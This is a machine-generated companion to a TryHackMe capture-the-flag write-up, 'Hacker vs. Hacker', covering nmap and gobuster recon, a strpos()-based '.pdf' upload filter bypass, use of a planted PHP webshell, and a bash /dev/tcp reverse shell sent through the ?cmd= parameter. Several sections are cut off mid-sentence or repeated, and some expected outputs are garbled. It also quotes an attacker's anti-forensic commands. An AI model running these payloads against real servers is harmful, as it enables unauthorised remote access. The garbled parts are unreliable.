# Hacker vs. Hacker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3738EF3628D4690D`
> Repository: Aymwvn/CTF-Writeups
> Original path: web/thm_hackervs.hacker/README.MD
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_hackervs.hacker/README.MD
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** TryHackMe
**Difficulty:** medium

## Description

Premise: the target server is already compromised before you even touch it. The room's hook is that you're not just breaking in — you're walking into a server where a *different* attacker got there first, patched the hole behind themselves, and planted their own backdoor. The job is to get in through what's left, read their tracks, and then turn their own persistence mechanism against them to reach root.

## Concept

Reproduce the documented solution for Hacker vs. Hacker and recover the flag.

## Objective

Reproduce the documented solution for Hacker vs. Hacker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Web Enumeration · File Upload Filter Bypass · PHP Webshell Exploitation · Reverse Shell Delivery via URL-Encoded Payload · Post-Exploitation Artifact Analysis · Recognizing Anti-Fo

## Tools

nmap, gobuster, dirb, curl, netcat, python, file, responder

## Phases

### recon: 1.1 Nmap scan

Command: Output: Why this step: Standard opener — map the surface before committing to an approach. Only SSH and HTTP are open, and with no creds yet, HTTP (port 80) is the only usable entry point, so web enumeration is next.

```bash
nmap -sV -O {target_ip}
```

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))

### exploitation: 3.1 Reading the upload form source

URL: view-source:http://{target_ip}/upload.php Relevant source: The page itself even taunts this directly: *"Hacked! If you dont want me to upload my shell, do better at filtering!"* — a signature left by whoever compromised this box before me, confirming the upload form is the intended (and already-exploited) entry point. Why this matters: The filter only checks that .pdf appears *somewhere* in the filename via strpos() — not that the file actually ends in .pdf. This is the exact filter-bypa

### enumeration: 3.2 Directory enumeration

Command: Key findings: Why this step: upload.php's source confirmed uploads land in a cvs/ folder ($target_dir = "cvs/"), but I still needed to confirm that directory is reachable/enumerable rather than assuming it. Gobuster confirms cvs/ exists and returns a 301 (redirect to trailing slash) rather than a 404 — real and browsable.

```bash
gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/big.txt
```

**Expected:** cvs      (Status: 301) [Size: 314] → http://{target_ip}/cvs/
css      (Status: 301) [Size: 314]
dist     (Status: 301) [Size: 315]
images   (Status: 301) [Size: 317]

### exploitation: 3.3 Confirming directory listing is off (expected) and finding the existing shell

http://{target_ip}/cvs/: Why this isn't a dead end: No directory listing just means I can't *browse* the folder — it doesn't mean files inside aren't reachable directly if I know (or guess) the filename. Given the room's premise (another hacker already uploaded something here), the natural next move was guessing a plausible shell filename that fits the .pdf-bypass pattern described in the source code itself. http://{target_ip}/cvs/shell.pdf.php: This confirms a webshell — named exactly the

**Expected:** Directory listing disabled
...
boom!

### analysis: 3.4 Confirming command execution

URL: http://{target_ip}/cvs/shell.pdf.php?cmd=id Output: Why this confirms exploitation: The ?cmd= parameter is being passed directly to a command-execution function server-side — id returning real output as www-data (Apache's low-privilege user) proves arbitrary command execution, not just file existence.

**Expected:** uid=33(www-data) gid=33(www-data) groups=33(www-data)
boom!

### exploitation: 3.5 Upgrading to a reverse shell

Payload (URL-decoded): As sent (URL-encoded) via the ?cmd= parameter: Listener: Result: Why this step: ?cmd=id proved command execution but that's a one-shot, non-interactive primitive — no working directory persistence, no easy follow-up commands. This bash -i >& /dev/tcp/... one-liner opens an interactive Bash session and redirects its input/output/error over a raw TCP socket back to my listener, turning single blind commands into a real interactive shell. %26 and %2F are URL-encoded & and / —

```bash
bash -c 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1'
```

**Expected:** listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 34542
www-data@b2r:/var/www/html/cvs$

### exploitation: 3.5 Upgrading to a reverse shell (command 2)

Payload (URL-decoded): As sent (URL-encoded) via the ?cmd= parameter: Listener: Result: Why this step: ?cmd=id proved command execution but that's a one-shot, non-interactive primitive — no working directory persistence, no easy follow-up commands. This bash -i >& /dev/tcp/... one-liner opens an interactive Bash session and redirects its input/output/error over a raw TCP socket back to my listener, turning single blind commands into a real interactive shell. %26 and %2F are URL-encoded & and / —

Documented artifact:
?cmd=bash -c 'bash -i >%26 %2Fdev%2Ftcp%2F192.168.164.247%2F4444 0>%261'

**Expected:** listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 34542
www-data@b2r:/var/www/html/cvs$

### exploitation: 3.5 Upgrading to a reverse shell (command 3)

Payload (URL-decoded): As sent (URL-encoded) via the ?cmd= parameter: Listener: Result: Why this step: ?cmd=id proved command execution but that's a one-shot, non-interactive primitive — no working directory persistence, no easy follow-up commands. This bash -i >& /dev/tcp/... one-liner opens an interactive Bash session and redirects its input/output/error over a raw TCP socket back to my listener, turning single blind commands into a real interactive shell. %26 and %2F are URL-encoded & and / —

```bash
nc -nlvp 4444
```

**Expected:** listening on [any] 4444 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 34542
www-data@b2r:/var/www/html/cvs$

### flag_recovery: 3.6 Locating and reading user.txt

Commands: Output: Q: user.txt A: Not captured — the flag value itself isn't visible in the screenshot (cut off before the cat output prints). Send it over and I'll drop it in.

```bash
find / -name "user.txt" 2>/dev/null
cat /home/lachlan/user.txt
```

**Expected:** Output: Q: user.

### flag_recovery: 3.6 Locating and reading user.txt (command 2)

Commands: Output: Q: user.txt A: Not captured — the flag value itself isn't visible in the screenshot (cut off before the cat output prints). Send it over and I'll drop it in.

```bash
/home/lachlan/user.txt
```

**Expected:** Output: Q: user.

### analysis: 4. Reading the Other Hacker's Trail

Command: Output: What this told me: ./cve.sh — the other attacker used a scripted CVE exploit to get their own initial foothold or escalate to lachlan. ./cve-patch.sh — they then patched the same vulnerability behind themselves, a classic "close the door I came through" move to stop anyone else (including legitimate admins) from using the same path in. vi /etc/cron.d/persistence — they planted a cron-based persistence mechanism. This turned out to be the actual key to root (see Section 5). echo

```bash
cat /home/lachlan/.bash_history
```

**Expected:** Output: What this told me: .

### analysis: 4. Reading the Other Hacker's Trail (command 2)

Command: Output: What this told me: ./cve.sh — the other attacker used a scripted CVE exploit to get their own initial foothold or escalate to lachlan. ./cve-patch.sh — they then patched the same vulnerability behind themselves, a classic "close the door I came through" move to stop anyone else (including legitimate admins) from using the same path in. vi /etc/cron.d/persistence — they planted a cron-based persistence mechanism. This turned out to be the actual key to root (see Section 5). echo

```bash
./cve.sh
./cve-patch.sh
vi /etc/cron.d/persistence
echo -e "[REDACTED — revealed to be the password reset for lachlan]" | passwd
ls -sf /dev/null /home/lachlan/.bash_history
```

**Expected:** Output: What this told me: .

## Lessons Learned

- This room's real lesson isn't any single exploit — it's how a chain of separately "minor" mistakes, made by two different people (a careless developer, and then a careless attacker), compounds into total compromise: 1.
- Filename substring checks are not extension checks.
- strpos($filename, ".pdf") is a classic beginner mistake that looks reasonable at a glance but is trivially defeated.
- The correct pattern is validating the *actual* extension (pathinfo($filename, PATHINFO_EXTENSION)) against a strict whitelist, combined with checking the file's real MIME type/magic bytes — never trust a filename string alone.
- A single command-injection webshell is a total loss of the web tier.
- Once ?cmd= executes arbitrary commands, there's no meaningful boundary left between "the web app" and "the operating system" — this is why upload validation, output encoding, and least-privilege service accounts (

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `web/thm_hackervs.hacker/README.MD`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_hackervs.hacker/README.MD

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
